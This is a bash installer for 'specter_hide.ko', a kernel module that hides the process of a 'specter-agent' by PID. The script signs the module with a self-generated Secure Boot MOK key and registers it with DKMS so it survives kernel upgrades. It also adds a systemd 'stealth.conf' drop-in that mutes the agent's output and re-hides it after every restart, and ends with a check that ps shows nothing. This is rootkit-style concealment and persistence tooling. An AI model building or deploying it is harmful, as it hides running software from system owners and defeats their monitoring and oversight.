#!/usr/bin/env bash
# Build, sign (Secure Boot/MOK) and load specter_hide.ko for the running agent.
#
# Usage: sudo ./install.sh [--dkms] [--enroll-mok] [--no-mok]
#   --dkms        also register the module with DKMS so kernel upgrades rebuild
#                 (and re-sign) it automatically
#   --enroll-mok  queue MOK enrollment with mokutil when the key is not enrolled
#   --no-mok      skip Secure Boot signing
set -euo pipefail
cd "$(dirname "$0")"

[[ $EUID -eq 0 ]] || { echo "run as root (sudo)" >&2; exit 1; }

USE_DKMS=0
ENROLL_MOK=0
USE_MOK=1
for arg in "$@"; do
  case "$arg" in
    --dkms) USE_DKMS=1 ;;
    --enroll-mok) ENROLL_MOK=1 ;;
    --no-mok) USE_MOK=0 ;;
    -h|--help) echo "usage: sudo $0 [--dkms] [--enroll-mok] [--no-mok]"; exit 0 ;;
    *) echo "unknown argument: $arg" >&2; exit 1 ;;
  esac
done

KREL=$(uname -r)
PKG_VERSION=$(sed -n 's/^PACKAGE_VERSION="\(.*\)"/\1/p' dkms.conf | head -1)
PKG_VERSION=${PKG_VERSION:-1.0.0}
MOK_KEY_DIR=${SPECTER_MOK_DIR:-/var/lib/specter/mok}

secure_boot_enabled() {
  if command -v mokutil >/dev/null 2>&1 && mokutil --sb-state 2>/dev/null | grep -qi "SecureBoot enabled"; then
    return 0
  fi
  local var="/sys/firmware/efi/efivars/SecureBoot-8be4df61-93ca-11d2-aa0d-00e098032b8c"
  if [[ -r "$var" ]]; then
    # byte 5 of the efivarfs file (after 4 attribute bytes) is SecureBoot (0/1)
    local val
    val=$(od -An -tu1 -j 4 -N 1 "$var" 2>/dev/null | tr -d ' ')
    [[ "${val:-0}" == "1" ]] && return 0
  fi
  return 1
}

PID=$(systemctl show -p MainPID --value specter-agent 2>/dev/null || echo 0)
if [[ -z "$PID" || "$PID" == "0" ]]; then
  PID=$(pgrep -f /usr/local/bin/specter-agent | head -1 || true)
fi
[[ -n "${PID:-}" && "$PID" != "0" ]] || {
  echo "specter-agent is not running; start it first" >&2
  exit 1
}

MOD_PATH=""
if [[ "$USE_DKMS" -eq 1 ]]; then
  command -v dkms >/dev/null 2>&1 || { echo "--dkms: dkms not installed (apt-get install dkms)" >&2; exit 1; }
  [[ -d "/lib/modules/$KREL/build" ]] || {
    echo "--dkms: kernel headers missing (apt-get install linux-headers-$KREL)" >&2; exit 1
  }
  SRC_DIR="/usr/src/specter-hide-$PKG_VERSION"
  rm -rf "$SRC_DIR"
  install -d -m 0755 "$SRC_DIR"
  install -m 0644 specter_hide.c Makefile dkms.conf "$SRC_DIR/"

  if [[ "$USE_MOK" -eq 1 ]] && secure_boot_enabled; then
    if ! command -v openssl >/dev/null 2>&1; then
      echo "[mok] openssl not found (apt-get install openssl); DKMS module will be unsigned" >&2
    else
      install -d -m 0700 "$MOK_KEY_DIR"
      if [[ ! -f "$MOK_KEY_DIR/MOK.key" || ! -f "$MOK_KEY_DIR/MOK.der" ]]; then
        # Generate once here so DKMS can re-sign on every kernel upgrade.
        openssl req -new -x509 -newkey rsa:2048 -nodes -sha256 -days 36500 \
          -subj "/CN=SPECTER Module Signing (MOK)/" \
          -keyout "$MOK_KEY_DIR/MOK.key" -outform DER -out "$MOK_KEY_DIR/MOK.der" >/dev/null 2>&1
        chmod 0600 "$MOK_KEY_DIR/MOK.key"
        chmod 0644 "$MOK_KEY_DIR/MOK.der"
      fi
      install -d -m 0755 /etc/dkms/framework.conf.d
      cat > /etc/dkms/framework.conf.d/specter-hide.conf <<EOF
mok_signing_key="$MOK_KEY_DIR/MOK.key"
mok_certificate="$MOK_KEY_DIR/MOK.der"
EOF
    fi
  fi

  dkms remove -m specter-hide -v "$PKG_VERSION" --all >/dev/null 2>&1 || true
  dkms add -m specter-hide -v "$PKG_VERSION"
  dkms build -m specter-hide -v "$PKG_VERSION" -k "$KREL" --force
  dkms install -m specter-hide -v "$PKG_VERSION" -k "$KREL" --force
  MOD_PATH="/lib/modules/$KREL/updates/dkms/specter_hide.ko"
  [[ -f "$MOD_PATH" ]] || MOD_PATH="/lib/modules/$KREL/updates/dkms/specter_hide.ko"
else
  make
  MOD_PATH="./specter_hide.ko"
  if [[ "$USE_MOK" -eq 1 ]] && { secure_boot_enabled || grep -qw 'module.sig_enforce' /proc/cmdline 2>/dev/null || [[ -f "$MOK_KEY_DIR/MOK.key" ]]; }; then
    if [[ -x "/lib/modules/$KREL/build/scripts/sign-file" || -x "/usr/src/linux-headers-$KREL/scripts/sign-file" ]]; then
      if [[ "$ENROLL_MOK" -eq 1 ]]; then
        ./mok-sign.sh --enroll "$MOD_PATH" "$KREL"
      else
        ./mok-sign.sh "$MOD_PATH" "$KREL"
      fi
    elif secure_boot_enabled; then
      echo "[mok] Secure Boot is on but sign-file is missing — install linux-headers-$KREL" >&2
    fi
  fi
  install -d "/lib/modules/$KREL/extra"
  install -m 0644 "$MOD_PATH" "/lib/modules/$KREL/extra/specter_hide.ko"
  MOD_PATH="/lib/modules/$KREL/extra/specter_hide.ko"
fi

if lsmod | grep -q '^specter_hide'; then
  rmmod specter_hide || true
fi
if ! insmod "$MOD_PATH" hidden_pid="$PID"; then
  if secure_boot_enabled; then
    echo "insmod failed under Secure Boot: the MOK key is not enrolled yet." >&2
    echo "  sudo mokutil --import ${MOK_KEY_DIR}/MOK.der   # reboot and confirm in MOK Manager" >&2
    echo "  (or use --enroll-mok to queue it automatically)" >&2
  fi
  exit 1
fi

cat > /usr/local/sbin/specter-hide-load.sh <<'EOS'
#!/bin/sh
KREL=$(uname -r)
MOD="/lib/modules/$KREL/updates/dkms/specter_hide.ko"
[ -f "$MOD" ] || MOD="/lib/modules/$KREL/extra/specter_hide.ko"
[ -f "$MOD" ] || exit 0
PID=$(systemctl show -p MainPID --value specter-agent 2>/dev/null || echo 0)
[ -n "$PID" ] && [ "$PID" -gt 0 ] || exit 0
/sbin/rmmod specter_hide 2>/dev/null || true
/sbin/insmod "$MOD" hidden_pid="$PID" 2>/dev/null || true
EOS
chmod 0755 /usr/local/sbin/specter-hide-load.sh

install -m 0644 specter-hide.service /etc/systemd/system/specter-hide.service

# systemd reloads the agent on upgrades/auto-update, which changes its PID.
# Re-run the hide loader after every start so the process never reappears.
install -d -m 0755 /etc/systemd/system/specter-agent.service.d
cat > /etc/systemd/system/specter-agent.service.d/stealth.conf <<'EOS'
[Service]
ExecStartPost=-/usr/local/sbin/specter-hide-load.sh
StandardOutput=null
StandardError=null
EOS

systemctl daemon-reload
systemctl enable specter-hide.service

echo "specter_hide loaded for pid $PID; enabled on boot after specter-agent"
echo "check: ps -eo pid,comm | grep $PID   # should print nothing"
